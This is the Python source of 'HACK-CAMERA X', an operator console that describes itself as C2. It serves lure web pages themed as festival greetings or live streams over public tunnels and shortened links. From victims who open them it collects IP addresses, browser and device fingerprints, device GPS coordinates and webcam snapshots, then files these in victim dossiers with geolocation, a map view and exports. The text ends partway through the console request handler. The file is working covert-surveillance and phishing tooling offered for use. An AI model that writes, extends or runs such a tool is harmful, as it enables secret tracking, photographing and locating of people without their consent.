#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""HACK-CAMERA X  //  C2 OPERATOR CONSOLE  (v3.0)

Successor of the HACK-CAMERA bash tool. Standard library only.

  * Payload server  (default 0.0.0.0:7777)  - serves the selected lure template,
    captures beacons, rich device fingerprints, GPS and webcam snapshots.
  * Operator console (127.0.0.1:8443)       - C2-style web GUI with Google Maps
    geolocation, marker tooltips, victim dossiers, event stream, capture
    gallery, exports and tunnel control.
  * Tunnel manager - cloudflared / ngrok auto-detect + manual public URL.

Run:  python hackcamx.py            (real operations DB)
      python hackcamx.py --demo     (seeded demo DB for UI evaluation)
"""

import argparse
import base64
import csv
import hashlib
import html as html_lib
import io
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request
import webbrowser
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import hcx_core as core
from hcx_core import (APP_NAME, CAPTURES_DIR, DATA_DIR, ROOT, STATIC_DIR, TEMPLATES,
                      TEMPLATES_DIR, TOOLS_DIR, VERSION, Config, GeoResolver, Store,
                      flag_emoji, ip_kind, is_public_ip, normalize_ip, parse_ua,
                      private_label)

MIME = {
    ".html": "text/html; charset=utf-8", ".css": "text/css; charset=utf-8",
    ".js": "application/javascript; charset=utf-8", ".json": "application/json; charset=utf-8",
    ".png": "image/png", ".jpg": "image/jpeg", ".jpeg": "image/jpeg", ".svg": "image/svg+xml",
    ".ico": "image/x-icon", ".gif": "image/gif", ".webp": "image/webp", ".txt": "text/plain; charset=utf-8",
}
IMAGE_MAGIC = ((b"\xff\xd8\xff", "jpg"), (b"\x89PNG\r\n\x1a\n", "png"), (b"RIFF", "webp"))
TRANSPARENT_GIF = (b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,"
                   b"\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;")
NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0)

# --------------------------------------------------------------------------
# Network helpers
# --------------------------------------------------------------------------


def port_in_use(port):
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.settimeout(0.25)
        return s.connect_ex(("127.0.0.1", port)) == 0


def lan_ips():
    ips = set()
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ips.add(s.getsockname()[0])
        s.close()
    except Exception:
        pass
    try:
        for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            ips.add(info[4][0])
    except Exception:
        pass
    return sorted(i for i in ips if i and not i.startswith("127."))


def client_ip(handler):
    """Resolve the real client IP, honouring tunnel/proxy headers."""
    for h in ("CF-Connecting-IP", "True-Client-IP", "X-Real-IP"):
        v = handler.headers.get(h)
        if v:
            ip = normalize_ip(v)
            if ip:
                return ip, h.lower()
    xff = handler.headers.get("X-Forwarded-For")
    if xff:
        ip = normalize_ip(xff.split(",")[0].strip())
        if ip:
            return ip, "x-forwarded-for"
    ip = normalize_ip(handler.client_address[0]) or handler.client_address[0]
    return ip, "peer"


def sanitize_fp(fp):
    """Whitelist + bound client fingerprint fields."""
    if not isinstance(fp, dict):
        return {}
    out = {}

    def _str(key, limit):
        v = fp.get(key)
        if isinstance(v, (str, int, float)) and not isinstance(v, bool):
            v = re.sub(r"[\x00-\x1f\x7f]", " ", str(v))[:limit].strip()
            return v or None
        return None

    for key, limit in (("screen", 24), ("lang", 24), ("langs", 120), ("tz", 64),
                       ("platform", 64), ("gpu", 96), ("battery", 32), ("conn", 16)):
        v = _str(key, limit)
        if v:
            out[key] = v
    for key, lo, hi in (("cores", 0, 256), ("tzoff", -900, 900), ("touch", 0, 1), ("dnt", 0, 1)):
        if key in fp:
            try:
                out[key] = max(lo, min(hi, int(float(fp[key]))))
            except Exception:
                pass
    if "mem" in fp:
        try:
            out["mem"] = max(0.0, min(1024.0, float(fp["mem"])))
        except Exception:
            pass
    return out


# --------------------------------------------------------------------------
# Application state
# --------------------------------------------------------------------------
class AppState:
    def __init__(self, demo=False):
        self.demo = demo
        self.lock = threading.RLock()
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        self.db_path = DATA_DIR / ("demo.db" if demo else "hackcamera.db")
        self.captures_dir = DATA_DIR / ("demo_captures" if demo else "captures")
        self.captures_dir.mkdir(parents=True, exist_ok=True)
        if demo:
            self.db_path.unlink(missing_ok=True)
        self.cfg = Config(DATA_DIR / "config.json")
        self.store = Store(self.db_path)
        self.resolver = GeoResolver(self.store, self._on_geo_result)
        self.payload_server = None
        self.payload_thread = None
        self.tunnel = TunnelManager(self)
        self.console_port = 8443
        self.started_at = time.time()
        self._geofail_notified = set()

    # ---- lifecycle ----
    def shutdown(self):
        try:
            self.stop_payload()
        except Exception:
            pass
        try:
            self.store.close()
        except Exception:
            pass

    def start_payload(self):
        with self.lock:
            if self.payload_server is not None:
                return True, ""
            port = int(self.cfg.get("port"))
            if port_in_use(port):
                return False, "port %d is already in use by another process" % port
            try:
                srv = PayloadServer(("0.0.0.0", port), PayloadHandler)
            except OSError as exc:
                return False, "cannot bind 0.0.0.0:%d — %s" % (port, exc)
            srv.app = self
            self.payload_server = srv
            self.payload_thread = threading.Thread(
                target=srv.serve_forever, kwargs={"poll_interval": 0.3},
                daemon=True, name="payload-server")
            self.payload_thread.start()
        self.store.event("SYS", "sys", "payload server ARMED on 0.0.0.0:%d · template=%s" % (
            port, self.cfg.get("template")))
        ttype = self.cfg.get("tunnel")
        if ttype in ("cloudflared", "ngrok"):
            threading.Thread(target=self.tunnel.start, args=(ttype,), daemon=True).start()
        return True, ""

    def stop_payload(self):
        with self.lock:
            try:
                self.tunnel.stop()
            except Exception:
                pass
            srv = self.payload_server
            self.payload_server = None
        if srv is not None:
            try:
                srv.shutdown()
                srv.server_close()
            except Exception:
                pass
            self.store.event("SYS", "sys", "payload server DISARMED (port %d)" % int(self.cfg.get("port")))
        return True

    def restart_payload(self):
        self.stop_payload()
        time.sleep(0.25)
        return self.start_payload()

    # ---- geolocation ----
    def _on_geo_result(self, ip, geo, source):
        victims = self.store.victims_by_ip(ip)
        if not victims:
            return
        if geo:
            for v in victims:
                self._apply_geo(v["id"], v["code"], geo)
        elif ip not in self._geofail_notified:
            self._geofail_notified.add(ip)
            for v in victims:
                if v.get("lat") is None:
                    self.store.event("GEOFAIL", "warn",
                                     "geolocation failed for %s (all providers)" % ip, v["id"], v["code"])

    def _apply_geo(self, vid, code, geo):
        self.store.update_victim(
            vid,
            country=geo.get("country", ""), country_code=geo.get("country_code", ""),
            region=geo.get("region", ""), city=geo.get("city", ""),
            postal=geo.get("postal", ""), continent=geo.get("continent", ""),
            lat=geo.get("lat"), lon=geo.get("lon"),
            geo_source=geo.get("provider", ""), geo_ts=time.time(),
            isp=geo.get("isp", ""), org=geo.get("org", ""),
            asn=geo.get("asn", ""), domain=geo.get("domain", ""),
            tz_ip=geo.get("timezone", ""), tz_abbr=geo.get("tz_abbr", ""),
            utc_offset=geo.get("utc_offset", ""),
            currency=geo.get("currency", ""), currency_code=geo.get("currency_code", ""),
            calling_code=geo.get("calling_code", ""),
        )
        loc = ", ".join(x for x in (geo.get("city"), geo.get("region"), geo.get("country")) if x) or geo.get("country", "?")
        self.store.event("GEO", "ok", "geo resolved · %s · %s · %s" % (
            loc, geo.get("isp") or "-", geo.get("asn") or "-"), vid, code)

    # ---- ingest: beacons / legacy hits ----
    def handle_hit(self, headers, ip, ip_source, payload=None):
        payload = payload if isinstance(payload, dict) else {}
        ua = (headers.get("User-Agent") or "")[:600]
        ref = (headers.get("Referer") or "")[:300]
        al = (headers.get("Accept-Language") or "")[:120]
        sid_raw = str(payload.get("sid") or "")
        sid = re.sub(r"[^A-Za-z0-9_.:-]", "", sid_raw)[:64]
        if len(sid) < 3:
            sid = "ua-" + hashlib.sha1((ip + "|" + ua).encode("utf-8", "replace")).hexdigest()[:16]
        fp = sanitize_fp(payload.get("fp"))
        gps = payload.get("geo") if isinstance(payload.get("geo"), dict) else None
        now = time.time()
        parsed = parse_ua(ua)
        victim = self.store.get_victim_by_sid(sid)
        is_new = False

        if victim is None:
            fields = {
                "ip": ip, "ip_type": ip_kind(ip) or "IPv4", "ip_source": ip_source,
                "ua": ua, "referer": ref, "accept_lang": al, "beacons": 1,
                "last_kind": "beacon", "first_seen": now, "last_seen": now,
            }
            fields.update(parsed)
            vid, code = self.store.create_victim(sid, **fields)
            is_new = True
            self.store.event("HIT", "alert", "new session %s · %s" % (code, ip), vid, code)
            if is_public_ip(ip):
                self.resolver.submit(ip)
            else:
                self.store.update_victim(vid, city=private_label(ip), geo_source="local")
            victim = self.store.get_victim(vid)
        else:
            vid, code = victim["id"], victim["code"]
            upd = {"last_seen": now, "beacons": (victim.get("beacons") or 0) + 1, "last_kind": "beacon"}
            if not victim.get("ua") and ua:
                upd["ua"] = ua
            if not victim.get("referer") and ref:
                upd["referer"] = ref
            if victim.get("os") in (None, "", "Unknown OS") and parsed.get("os") != "Unknown OS":
                for k in ("os", "os_version", "browser", "browser_version", "device"):
                    upd[k] = parsed[k]
            moved = bool(ip and victim.get("ip") != ip)
            if moved:
                upd.update(ip=ip, ip_type=ip_kind(ip) or victim.get("ip_type") or "", ip_source=ip_source)
                if is_public_ip(ip):
                    upd.update(lat=None, lon=None)
                    self.resolver.submit(ip, force=True)
                else:
                    upd.update(city=private_label(ip), geo_source="local", lat=None, lon=None)
            self.store.update_victim(vid, **upd)
            self.store.event("BEACON", "info", "beacon #%d · %s%s" % (
                upd["beacons"], ip, " · IP changed" if moved else ""), vid, code)
            cur = self.store.get_victim(vid)
            if cur and cur.get("lat") is None and is_public_ip(cur.get("ip") or "") and not moved:
                self.resolver.submit(cur["ip"])

        if fp:
            colmap = {"screen": "screen", "lang": "lang", "langs": "langs", "tz": "tz_client",
                      "tzoff": "tzoff", "platform": "platform", "cores": "cores", "mem": "memory",
                      "gpu": "gpu", "battery": "battery", "touch": "touch", "conn": "conn", "dnt": "dnt"}
            upd2 = {col: fp[k] for k, col in colmap.items() if k in fp and fp[k] not in ("", None)}
            if upd2:
                self.store.update_victim(vid, **upd2)

        if gps:
            try:
                glat, glon = float(gps.get("lat")), float(gps.get("lon"))
                if -90 <= glat <= 90 and -180 <= glon <= 180:
                    acc = gps.get("acc")
                    acc = int(acc) if isinstance(acc, (int, float)) and 0 <= acc <= 100000 else 0
                    self.store.update_victim(vid, gps_lat=glat, gps_lon=glon, gps_acc=acc)
                    self.store.event("GPS", "ok", "device GPS locked · %.5f, %.5f (±%dm)" % (
                        glat, glon, acc), vid, code)
            except Exception:
                pass
        return self.store.get_victim(vid), is_new

    # ---- ingest: client-side events from the capture engine ----
    CLIENT_EVENTS = {
        "cam_granted": ("CAM_OK", "ok", "camera permission GRANTED by target"),
        "cam_denied": ("CAM_DENY", "warn", "camera permission DENIED (%s)"),
        "cam_unsupported": ("CAM_ERR", "warn", "camera API unavailable — insecure context or old browser"),
        "cam_timeout": ("CAM_ERR", "warn", "camera stream timed out"),
        "gps_denied": ("GPS_DENY", "warn", "device GPS denied / unavailable (%s)"),
        "page_close": ("PAGE", "info", "target left the page"),
    }

    def handle_client_event(self, headers, ip, ip_source, payload):
        kind = str(payload.get("kind") or "")
        if kind not in self.CLIENT_EVENTS:
            return False
        detail = re.sub(r"[^A-Za-z0-9_. -]", "", str(payload.get("detail") or ""))[:40]
        ev_kind, level, template = self.CLIENT_EVENTS[kind]
        sid = str(payload.get("sid") or "")
        victim = self.store.get_victim_by_sid(re.sub(r"[^A-Za-z0-9_.:-]", "", sid)[:64]) if sid else None
        if victim is None:
            victim, _ = self.handle_hit(headers, ip, ip_source, payload)
        msg = template % detail if "%s" in template else template
        self.store.event(ev_kind, level, msg, victim["id"], victim["code"])
        return True

    # ---- ingest: webcam snapshot upload ----
    def handle_upload(self, headers, ip, ip_source, payload):
        sid = re.sub(r"[^A-Za-z0-9_.:-]", "", str(payload.get("sid") or ""))[:64]
        victim = self.store.get_victim_by_sid(sid) if sid else None
        if victim is None:
            victim, _ = self.handle_hit(headers, ip, ip_source, {"sid": sid})
        image = payload.get("image")
        if not isinstance(image, str):
            return False, "missing image"
        m = re.match(r"^data:image/(?:jpeg|jpg|png|webp);base64,", image)
        b64 = image.split(",", 1)[1] if m else image
        if len(b64) > 9 * 1024 * 1024:
            return False, "image too large"
        try:
            raw = base64.b64decode(b64, validate=False)
        except Exception:
            return False, "invalid base64"
        if len(raw) < 256:
            return False, "image too small"
        ext = ""
        for magic, ex in IMAGE_MAGIC:
            if raw.startswith(magic):
                ext = ex
                break
        if ext == "webp" and raw[8:12] != b"WEBP":
            ext = ""
        if not ext:
            return False, "unsupported image format"
        vid, code = victim["id"], victim["code"]
        try:
            seq = max(0, min(999, int(payload.get("seq") or 0)))
            w = max(0, min(10000, int(payload.get("w") or 0)))
            h = max(0, min(10000, int(payload.get("h") or 0)))
        except Exception:
            seq, w, h = 0, 0, 0
        vdir = self.captures_dir / ("v%d" % vid)
        vdir.mkdir(parents=True, exist_ok=True)
        stamp = time.strftime("%Y%m%d-%H%M%S")
        name = "%s_%02d.%s" % (stamp, seq, ext)
        target = vdir / name
        k = 1
        while target.exists():
            k += 1
            name = "%s_%02d-%d.%s" % (stamp, seq, k, ext)
            target = vdir / name
        target.write_bytes(raw)
        rel = "v%d/%s" % (vid, name)
        self.store.add_capture(vid, code, "webcam", rel, len(raw), w, h)
        self.store.update_victim(vid, last_seen=time.time())
        self.store.event("SNAP", "cap", "snapshot #%d captured (%d KB, %dx%d)" % (
            seq or 0, max(1, len(raw) // 1024), w, h), vid, code)
        return True, rel

    # ---- console actions ----
    def patch_config(self, patch):
        clean = Config.validate(patch, partial=True)
        old = self.cfg.all()
        with self.cfg.lock:
            self.cfg.data.update(clean)
            self.cfg.save()
        restarted = False
        if self.payload_server is not None and self.cfg.get("port") != old.get("port"):
            restarted = True
            threading.Thread(target=self.restart_payload, daemon=True).start()
        if self.cfg.get("tunnel") != old.get("tunnel"):
            if self.cfg.get("tunnel") == "none":
                self.tunnel.stop()
            elif self.payload_server is not None:
                threading.Thread(target=self.tunnel.start, args=(self.cfg.get("tunnel"),), daemon=True).start()
        if clean:
            self.store.event("SYS", "sys", "config updated: " + ", ".join(sorted(clean.keys())))
        return {"config": self.cfg.all(), "restarted": restarted}

    def links(self):
        port = int(self.cfg.get("port"))
        lans = lan_ips()
        lan_url = ("http://%s:%d/" % (lans[0], port)) if lans else ""
        manual = (self.cfg.get("public_url") or "").strip().rstrip("/")
        turl = (self.tunnel.url or "").rstrip("/")
        armed = self.payload_server is not None
        if not armed:
            active, source = "", "offline"
        elif manual:
            active, source = manual + "/", "manual"
        elif turl:
            active, source = turl + "/", "tunnel"
        elif lan_url:
            active, source = lan_url, "lan"
        else:
            active, source = "http://127.0.0.1:%d/" % port, "local"
        return {"active": active, "source": source, "lan": lan_url, "lan_ips": lans,
                "tunnel_url": turl, "manual": manual, "port": port, "listening": armed}

    def state(self):
        now = time.time()
        victims = self.store.list_victims()
        for v in victims:
            age = max(0.0, now - (v.get("last_seen") or now))
            v["age"] = round(age, 1)
            v["state"] = "live" if age <= 90 else ("recent" if age <= 900 else "stale")
            v["flag"] = v.get("flag") or flag_emoji(v.get("country_code"))
            v["has_geo"] = v.get("lat") is not None and v.get("lon") is not None
        events = self.store.list_events(90)
        captures = self.store.list_captures(150)
        for c in captures:
            c["url"] = "/capture/" + c["file"]
        return {
            "now": now,
            "app": {"name": APP_NAME, "version": VERSION, "demo": self.demo},
            "status": {
                "payload_running": self.payload_server is not None,
                "payload_port": int(self.cfg.get("port")),
                "console_port": self.console_port,
                "uptime": int(now - self.started_at),
                "tunnel": self.tunnel.status(),
            },
            "config": self.cfg.all(),
            "link": self.links(),
            "stats": self.store.stats(),
            "victims": victims,
            "events": events,
            "captures": captures,
        }

    def self_test(self, ua):
        geo = core.lookup_self()
        now = time.time()
        parsed = parse_ua(ua)
        ip = (geo or {}).get("ip") or "127.0.0.1"
        sid = "selftest-%d" % int(now * 1000)
        fields = {"callsign": "SELF-TEST", "note": "Operator self-test session", "origin": 2,
                  "ip": ip, "ip_type": ip_kind(ip) or "IPv4", "ip_source": "selftest",
                  "ua": ua[:600], "beacons": 1, "last_kind": "selftest"}
        fields.update(parsed)
        vid, code = self.store.create_victim(sid, **fields)
        self.store.event("HIT", "alert", "new session %s · %s (self-test)" % (code, ip), vid, code)
        if geo:
            self.store.geo_cache_put(ip, geo.get("provider", ""), geo)
            self._apply_geo(vid, code, geo)
        else:
            self.store.event("GEOFAIL", "warn", "self-test: public IP lookup failed", vid, code)
        return self.store.get_victim(vid)

    def set_note(self, vid, callsign, note):
        victim = self.store.get_victim(int(vid))
        if not victim:
            return False
        callsign = re.sub(r"[^\w \-.]", "", str(callsign or ""))[:24].strip()
        note = str(note or "").strip()[:240]
        self.store.update_victim(int(vid), callsign=callsign, note=note)
        return True

    def purge(self, vid=None, purge_all=False):
        removed = 0
        if purge_all:
            files = self.store.purge_all()
            self.store.event("SYS", "sys", "OPERATOR PURGE — all session data wiped")
        elif vid is not None:
            victim = self.store.get_victim(int(vid))
            if not victim:
                return 0
            files = self.store.purge_victim(int(vid))
            self.store.event("SYS", "sys", "session %s purged by operator" % victim["code"])
        else:
            return 0
        for rel in files:
            try:
                p = (self.captures_dir / rel).resolve()
                if p.is_file() and str(p).startswith(str(self.captures_dir.resolve())):
                    p.unlink()
                    removed += 1
            except Exception:
                pass
        return removed

    def shorten(self, url):
        url = (url or "").strip()
        if not re.match(r"^https?://", url):
            return False, "no active http(s) link to shorten"
        provider = self.cfg.get("shortener")
        try:
            if provider == "tinyurl":
                api = "https://tinyurl.com/api-create.php?url=" + urllib.parse.quote(url, safe="")
            else:
                api = "https://is.gd/create.php?format=simple&url=" + urllib.parse.quote(url, safe="")
            req = urllib.request.Request(api, headers={"User-Agent": "HCX-C2/3.0"})
            with urllib.request.urlopen(req, timeout=8) as resp:
                text = resp.read(2048).decode("utf-8", "replace").strip()
            if text.startswith("http") and len(text) < 300:
                return True, text
            return False, text[:160] or "shortener rejected the URL"
        except Exception as exc:
            return False, "shortener unreachable (%s)" % exc

    # ---- exports ----
    def export_victims(self, fmt):
        victims = list(reversed(self.store.list_victims()))  # chronological
        if fmt == "json":
            pub = [{k: v for k, v in d.items() if k not in ("age", "state", "has_geo")} for d in victims]
            for d in pub:
                d["flag"] = flag_emoji(d.get("country_code"))
            return json.dumps({"app": APP_NAME, "version": VERSION, "exported": time.time(),
                               "victims": pub}, indent=2, ensure_ascii=False)
        if fmt == "ips":
            lines = []
            for v in victims:
                lines.append("IP                   : %s" % (v.get("ip") or ""))
                lines.append("IP Type              : %s" % (v.get("ip_type") or ""))
                lines.append("User OS              : %s" % (v.get("os") or "Unknown OS"))
                lines.append("Version              : %s;" % (v.get("os_version") or ""))
                lines.append("Browser              : %s" % (v.get("browser") or "Unknown Browser"))
                loc = ", ".join(x for x in (v.get("city"), v.get("country"), v.get("continent")) if x)
                if loc:
                    lines.append("Location             : %s" % loc)
                if v.get("lat") is not None:
                    lines.append("GeoLocation(lat, lon): %s, %s" % (v.get("lat"), v.get("lon")))
                if v.get("currency"):
                    lines.append("Currency             : %s" % v.get("currency"))
            return "\n".join(lines) + ("\n" if lines else "")
        buf = io.StringIO()
        writer = csv.writer(buf, lineterminator="\n")
        writer.writerow(["code", "callsign", "origin", "first_seen", "last_seen", "ip", "ip_type",
                         "country", "country_code", "region", "city", "postal", "continent",
                         "lat", "lon", "gps_lat", "gps_lon", "isp", "org", "asn", "domain",
                         "timezone", "currency", "os", "os_version", "browser", "browser_version",
                         "device", "screen", "language", "gpu", "battery", "beacons", "captures",
                         "note", "ua"])
        for v in victims:
            writer.writerow([v.get(k, "") if v.get(k) is not None else "" for k in (
                "code", "callsign", "origin", "first_seen", "last_seen", "ip", "ip_type",
                "country", "country_code", "region", "city", "postal", "continent",
                "lat", "lon", "gps_lat", "gps_lon", "isp", "org", "asn", "domain",
                "timezone", "currency", "os", "os_version", "browser", "browser_version",
                "device", "screen", "lang", "gpu", "battery", "beacons", "captures",
                "note", "ua")])
        return buf.getvalue()


# --------------------------------------------------------------------------
# Tunnel manager (cloudflared / ngrok)
# --------------------------------------------------------------------------
class TunnelManager:
    CLOUDFLARED_RE = re.compile(r"https://[a-z0-9-]+\.trycloudflare\.com")
    NGROK_RE = re.compile(r"https://[a-z0-9.-]+\.ngrok(?:-free)?\.(?:app|io|dev)")

    def __init__(self, app):
        self.app = app
        self.lock = threading.RLock()
        self.proc = None
        self.kind = ""
        self.url = ""
        self.error = ""

    def status(self):
        with self.lock:
            running = bool(self.proc and self.proc.poll() is None)
            return {"running": running, "kind": self.kind, "url": self.url, "error": self.error}

    def find_bin(self, kind):
        cfg_path = (self.app.cfg.get(kind + "_path") or "").strip()
        cands = []
        if cfg_path:
            cands.append(cfg_path)
        w = shutil.which(kind)
        if w:
            cands.append(w)
        exe = kind + (".exe" if os.name == "nt" else "")
        cands += [str(TOOLS_DIR / exe), str(TOOLS_DIR / kind)]
        for c in cands:
            if c and Path(c).is_file():
                return c
        return ""

    def start(self, kind=None):
        with self.lock:
            self._stop_locked()
        kind = kind or self.app.cfg.get("tunnel") or "none"
        if kind == "none":
            return False, "tunnel type is 'none' — select cloudflared or ngrok (or set a manual public URL)"
        exe = self.find_bin(kind)
        if not exe:
            msg = ("%s binary not found — download %s and place it in tools/ "
                   "(or set its path in Settings)" % (kind, kind + (".exe" if os.name == "nt" else "")))
            with self.lock:
                self.error = msg
                self.kind = kind
            self.app.store.event("SYS", "warn", "tunnel start failed: " + msg)
            return False, msg
        port = int(self.app.cfg.get("port"))
        if kind == "cloudflared":
            cmd = [exe, "tunnel", "--url", "http://127.0.0.1:%d" % port, "--no-autoupdate"]
        else:
            cmd = [exe, "http", str(port), "--log", "stdout", "--log-format", "json"]
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                    stdin=subprocess.DEVNULL, text=True, encoding="utf-8",
                                    errors="replace", creationflags=NO_WINDOW)
        except Exception as exc:
            with self.lock:
                self.error = "%s failed to start: %s" % (kind, exc)
            return False, self.error
        with self.lock:
            self.proc = proc
            self.kind = kind
            self.url = ""
            self.error = ""
        self.app.store.event("SYS", "sys", "tunnel starting (%s) → 127.0.0.1:%d" % (kind, port))
        threading.Thread(target=self._reader, args=(proc, kind), daemon=True, name="tunnel-reader").start()
        return True, ""

    def _reader(self, proc, kind):
        try:
            for line in proc.stdout:
                m = self.CLOUDFLARED_RE.search(line) or self.NGROK_RE.search(line)
                if m:
                    with self.lock:
                        if self.proc is proc and not self.url:
                            self.url = m.group(0)
                            self.error = ""
                    self.app.store.event("SYS", "ok", "tunnel ONLINE: %s" % m.group(0))
            rc = proc.wait()
            with self.lock:
                if self.proc is proc and rc not in (0, None) and not self.url:
                    self.error = "%s exited with code %s before publishing a URL" % (kind, rc)
                    self.app.store.event("SYS", "warn", "tunnel failure: " + self.error)
        except Exception:
            pass

    def _stop_locked(self):
        proc, kind = self.proc, self.kind
        self.proc = None
        self.url = ""
        self.kind = ""
        if proc is not None:
            try:
                proc.terminate()
                try:
                    proc.wait(timeout=2)
                except Exception:
                    proc.kill()
            except Exception:
                pass
            self.app.store.event("SYS", "sys", "tunnel (%s) stopped" % (kind or "?"))

    def stop(self):
        with self.lock:
            self._stop_locked()


# --------------------------------------------------------------------------
# HTTP servers
# --------------------------------------------------------------------------
class PayloadServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True
    request_queue_size = 64
    app = None


class ConsoleServer(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True
    request_queue_size = 64
    app = None


class BaseHandler(BaseHTTPRequestHandler):
    server_version = "HCX/3.0"
    sys_version = ""
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):  # silence default stderr spam
        pass

    def _headers(self, status, ctype, length, extra=None, cache="no-store"):
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(length))
        self.send_header("Cache-Control", cache)
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "no-referrer")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()

    def send_bytes(self, body, ctype, status=200, extra=None, cache="no-store"):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self._headers(status, ctype, len(body), extra, cache)
        if self.command != "HEAD":
            try:
                self.wfile.write(body)
            except Exception:
                pass

    def send_json(self, obj, status=200, extra=None):
        body = json.dumps(obj, ensure_ascii=False, default=str).encode("utf-8")
        self.send_bytes(body, "application/json; charset=utf-8", status, extra)

    def send_error_json(self, msg, status=400, extra=None):
        self.send_json({"ok": False, "error": msg}, status, extra)

    def read_json(self, limit=65536):
        try:
            n = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            return None, "bad content-length"
        if n <= 0:
            return (None, "empty body") if limit < 0 else ({}, None)
        if n > limit:
            self.close_connection = True
            return None, "payload too large"
        raw = self.rfile.read(n)
        try:
            obj = json.loads(raw.decode("utf-8", "replace"))
        except Exception:
            return None, "invalid json"
        if not isinstance(obj, dict):
            return None, "invalid json"
        return obj, None


class PayloadHandler(BaseHandler):
    """Public-facing payload server: lure page + beacon/upload endpoints."""

    def _cors(self):
        origin = self.headers.get("Origin") or ""
        port = self.server.app.console_port
        if origin in ("http://127.0.0.1:%d" % port, "http://localhost:%d" % port):
            return {"Access-Control-Allow-Origin": origin, "Vary": "Origin",
                    "Access-Control-Allow-Methods": "POST, OPTIONS",
                    "Access-Control-Allow-Headers": "Content-Type"}
        return {}

    def do_OPTIONS(self):
        cors = self._cors()
        if not cors:
            return self.send_error_json("forbidden origin", 403)
        self._headers(204, "text/plain", 0, cors)

    def do_GET(self):
        app = self.server.app
        path = urllib.parse.urlsplit(self.path).path
        if path in ("/", "/index.html", "/index.php"):
            html = self._render_template(app)
            if html is None:
                return self.send_bytes("Not Found", "text/plain; charset=utf-8", 404)
            return self.send_bytes(html, "text/html; charset=utf-8")
        if path == "/assets/app.js":
            f = TEMPLATES_DIR / "_engine.js"
            if not f.is_file():
                return self.send_bytes("// missing engine", "application/javascript", 404)
            cache = "public, max-age=60" if self.headers.get("Origin") else "no-store"
            return self.send_bytes(f.read_bytes(), "application/javascript; charset=utf-8", cache=cache)
        if path == "/ip.php":
            ip, src = client_ip(self)
            try:
                app.handle_hit(self.headers, ip, src, {"sid": ""})
            except Exception:
                pass
            return self.send_bytes(TRANSPARENT_GIF, "image/gif", 200, cache="no-store")
        if path == "/robots.txt":
            return self.send_bytes("User-agent: *\nDisallow: /\n", "text/plain; charset=utf-8")
        if path == "/favicon.ico":
            return self.send_bytes(b"", "image/x-icon", 204)
        return self.send_bytes("Not Found", "text/plain; charset=utf-8", 404)

    def _render_template(self, app):
        tpl = app.cfg.get("template")
        meta = TEMPLATES.get(tpl)
        if not meta:
            return None
        f = TEMPLATES_DIR / meta["file"]
        if not f.is_file():
            return None
        html = f.read_text(encoding="utf-8", errors="replace")
        cfg = {"template": tpl, "burst": int(app.cfg.get("burst") or 6),
               "interval": float(app.cfg.get("interval") or 3),
               "gps": bool(app.cfg.get("gps"))}
        inject = "<script>window.HCX_CFG=%s;</script>" % json.dumps(cfg)
        if "<!--HCX_CFG-->" in html:
            html = html.replace("<!--HCX_CFG-->", inject)
        else:
            html = html.replace("</head>", inject + "</head>", 1)
        html = html.replace("{{FESTIVAL}}", html_lib.escape(app.cfg.get("festival") or "Diwali"))
        html = html.replace("{{STREAM_TITLE}}", html_lib.escape(app.cfg.get("stream_title") or "Exclusive Live Event"))
        return html

    def do_POST(self):
        app = self.server.app
        path = urllib.parse.urlsplit(self.path).path
        cors = self._cors()
        if path == "/api/beacon":
            data, err = self.read_json(65536)
            if err:
                return self.send_error_json(err, 400, cors)
            ip, src = client_ip(self)
            try:
                victim, is_new = app.handle_hit(self.headers, ip, src, data)
            except Exception as exc:
                return self.send_error_json("ingest error", 500, cors)
            return self.send_json({"ok": True, "session": victim["code"] if victim else "", "new": is_new}, 200, cors)
        if path in ("/api/upload", "/save.php", "/upload.php"):
            data, err = self.read_json(12 * 1024 * 1024)
            if err:
                return self.send_error_json(err, 400, cors)
            ip, src = client_ip(self)
            try:
                ok, res = app.handle_upload(self.headers, ip, src, data)
            except Exception as exc:
                return self.send_error_json("upload error", 500, cors)
            if not ok:
                return self.send_error_json(res, 400, cors)
            return self.send_json({"ok": True, "file": res}, 200, cors)
        if path == "/api/event":
            data, err = self.read_json(8192)
            if err:
                return self.send_error_json(err, 400, cors)
            ip, src = client_ip(self)
            try:
                app.handle_client_event(self.headers, ip, src, data)
            except Exception:
                pass
            return self.send_json({"ok": True}, 200, cors)
        return self.send_error_json("not found", 404, cors)

    def do_HEAD(self):
        self.do_GET()


class ConsoleHandler(BaseHandler):
    """Operator console: localhost-only GUI + control API."""

    def _host_ok(self):
        port = self.server.app.console_port
        host = (self.headers.get("Host") or "").lower()
        return host in ("127.0.0.1:%d" % port, "localhost:%d" % port, "127.0.0.1", "localhost")

    def do_GET(self):
        if not self._host_ok():
            return self.send_error_json("forbidden host", 403)
        app = self.server.app
        parts = urllib.parse.urlsplit(self.path)
        path = parts.path
        qs = urllib.parse.parse_qs(parts.query)

        if path in ("/", "/index.html"):
            f = STATIC_DIR / "index.html"
            if not f.is_file():
                return self.send_bytes("console UI missing", "text/plain", 404)
            return self.send_bytes(f.read_bytes(), "text/html; charset=utf-8")
        if path.startswith("/static/"):
            return self._serve_file(STATIC_DIR, path[len("/static/"):])
        if path.startswith("/capture/"):
            return self._serve_file(app.captures_dir, path[len("/capture/"):])
